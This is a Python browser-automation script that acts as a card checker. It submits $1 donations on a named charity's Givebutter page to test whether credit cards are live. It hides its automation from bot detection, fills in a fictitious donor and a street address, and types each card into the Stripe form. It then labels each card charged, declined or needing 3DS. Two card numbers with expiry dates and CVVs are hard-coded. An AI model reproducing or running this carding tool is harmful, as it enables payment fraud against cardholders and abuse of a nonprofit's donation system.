import asyncio
import json
import random
import sys
from playwright.async_api import async_playwright

sys.stdout.reconfigure(line_buffering=True)


async def check_givebutter(card_input):
    parts = card_input.replace("/", "|").split("|")
    if len(parts) < 4:
        return {"status": "ERROR", "message": "Invalid Format"}

    cc, mm, yy, cvv = parts[0].strip(), parts[1].strip(), parts[2].strip(), parts[3].strip()
    if len(yy) == 2:
        yy = "20" + yy

    async with async_playwright() as pw:
        browser = await pw.chromium.launch(headless=True, args=[
            "--no-sandbox", "--disable-setuid-sandbox", "--disable-dev-shm-usage",
            "--disable-blink-features=AutomationControlled"
        ])
        ctx = await browser.new_context(
            user_agent="Mozilla/5.0 (Linux; Android 10; K) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/139.0.0.0 Mobile Safari/537.36",
            viewport={"width": 412, "height": 915},
            locale="en-US",
            is_mobile=True,
            has_touch=True
        )

        await ctx.add_init_script("Object.defineProperty(navigator, 'webdriver', {get: () => undefined});")

        page = await ctx.new_page()

        response_data = {"status": None, "body": None}

        async def handle_response(response):
            if "campaign-api/flow/donate" in response.url and response.request.method == "POST":
                response_data["status"] = response.status
                try:
                    response_data["body"] = await response.text()
                except Exception:
                    pass

        page.on("response", handle_response)

        try:
            print("[*] Opening Givebutter page...", flush=True)
            await page.goto("https://givebutter.com/embed/c/mfspdx", wait_until="networkidle", timeout=60000)
            await page.wait_for_timeout(6000)

            target_frame = None
            for _ in range(30):
                for f in page.frames:
                    if "givebutter.com" in (f.url or ""):
                        target_frame = f
                        break
                if target_frame:
                    break
                await page.wait_for_timeout(1000)

            if not target_frame:
                return {"status": "ERROR", "message": "Givebutter iframe not found"}

            print("[+] Found Givebutter iframe", flush=True)

            try:
                amt = target_frame.locator('input[name="amount"], input[placeholder*="amount" i], input[placeholder*="0.00" i]').first
                if await amt.count() > 0:
                    await amt.click()
                    await amt.fill("1")
                    await page.wait_for_timeout(1000)
                    print("[+] Amount filled", flush=True)
            except Exception as e:
                print(f"[!] Amount fill error: {e}", flush=True)

            for btn_text in ["Continue", "Next", "Donate"]:
                try:
                    btn = target_frame.locator(f'button:has-text("{btn_text}")').first
                    if await btn.count() > 0 and await btn.is_visible():
                        await btn.click(timeout=5000)
                        await page.wait_for_timeout(2000)
                        print(f"[+] Clicked {btn_text}", flush=True)
                        break
                except Exception:
                    pass

            for field, value in [
                ('input[name="first_name"], input[name="firstName"]', "Wafa"),
                ('input[name="last_name"], input[name="lastName"]', "Bro"),
                ('input[name="email"], input[type="email"]', f"wafa{random.randint(1000, 9999)}@gmail.com"),
                ('input[name="address_1"], input[name="address1"]', "W232N2950 Roundy Cir E"),
                ('input[name="city"]', "Pewaukee"),
                ('input[name="zipcode"], input[name="zip"]', "53072"),
            ]:
                try:
                    el = target_frame.locator(field).first
                    if await el.count() > 0:
                        await el.click()
                        await el.fill("")
                        await el.type(value, delay=30)
                except Exception:
                    pass

            try:
                state_sel = target_frame.locator('select[name="state"]').first
                if await state_sel.count() > 0:
                    await state_sel.select_option("WI")
            except Exception:
                pass

            await page.wait_for_timeout(1500)

            for btn_text in ["Continue", "Next", "Pay", "Donate"]:
                try:
                    btn = target_frame.locator(f'button:has-text("{btn_text}")').first
                    if await btn.count() > 0 and await btn.is_visible():
                        await btn.click(timeout=5000)
                        await page.wait_for_timeout(3000)
                        print(f"[+] Clicked {btn_text} after info", flush=True)
                        break
                except Exception:
                    pass

            card_frame = None
            for _ in range(30):
                for f in page.frames:
                    if "js.stripe.com" in (f.url or "") or "elements" in (f.url or ""):
                        card_frame = f
                        break
                if card_frame:
                    break
                await page.wait_for_timeout(1000)

            if not card_frame:
                return {"status": "ERROR", "message": "Stripe iframe not found"}

            print("[+] Found Stripe iframe", flush=True)

            async def type_card(field_selectors, value):
                for sel in field_selectors:
                    try:
                        loc = card_frame.locator(sel).first
                        if await loc.count() > 0:
                            await loc.click()
                            await page.keyboard.type(value, delay=100)
                            await page.keyboard.press("Tab")
                            await page.wait_for_timeout(500)
                            return True
                    except Exception:
                        continue
                return False

            print("[*] Typing card details...", flush=True)
            await type_card(['input[name="cardnumber"]', 'input[name="number"]', 'input[autocomplete="cc-number"]'], cc)
            await type_card(['input[name="exp-date"]', 'input[name="expiry"]', 'input[autocomplete="cc-exp"]'], f"{mm}/{yy[-2:]}")
            await type_card(['input[name="cvc"]', 'input[autocomplete="cc-csc"]'], cvv)

            await page.wait_for_timeout(2000)

            print("[*] Clicking final Donate...", flush=True)
            for btn_text in ["Donate", "Pay", "Submit", "Give"]:
                try:
                    btn = target_frame.locator(f'button:has-text("{btn_text}")').last
                    if await btn.count() > 0 and await btn.is_visible():
                        await btn.click(timeout=5000)
                        print(f"[+] Final {btn_text} clicked", flush=True)
                        break
                except Exception:
                    pass

            print("[*] Waiting for response...", flush=True)
            for _ in range(60):
                await page.wait_for_timeout(1000)
                if response_data["body"]:
                    break

            if not response_data["body"]:
                return {"status": "ERROR", "message": "No response from server (timeout)"}

            print(f"[+] Response Status: {response_data['status']}", flush=True)
            print(f"[+] Response Body: {response_data['body'][:300]}", flush=True)

            try:
                res_json = json.loads(response_data["body"])

                if "errors" in res_json and res_json["errors"]:
                    if isinstance(res_json["errors"], dict):
                        err_msg = list(res_json["errors"].values())[0]
                        if isinstance(err_msg, list):
                            err_msg = err_msg[0]
                    else:
                        err_msg = str(res_json["errors"][0])
                    return {"status": "DECLINED", "message": str(err_msg)}

                session_data = res_json.get("session", {}).get("data", {})

                if session_data.get("requires_action"):
                    return {"status": "OTP_REQUIRED", "message": "3DS/OTP Required"}

                success_data = session_data.get("success_data") or res_json.get("success_data")
                if success_data and success_data.get("charged", 0) > 0:
                    return {
                        "status": "CHARGED",
                        "message": f"Charged ${success_data.get('charged')} | ID: {success_data.get('id')}"
                    }

                return {"status": "DECLINED", "message": "Unknown decline"}

            except json.JSONDecodeError:
                return {"status": "ERROR", "message": f"Invalid JSON: {response_data['body'][:100]}"}

        except Exception as e:
            return {"status": "ERROR", "message": f"Exception: {str(e)[:150]}"}
        finally:
            await browser.close()


async def main():
    cards = [
        "4194997006354661|12|26|176",
        "4141700004947146|03|2027|689"
    ]

    for card in cards:
        print(f"\n{'=' * 60}", flush=True)
        print(f"[*] Checking: {card}", flush=True)
        print(f"{'=' * 60}", flush=True)
        result = await check_givebutter(card)
        print(f"[+] Result: {result}", flush=True)


if __name__ == "__main__":
    asyncio.run(main())
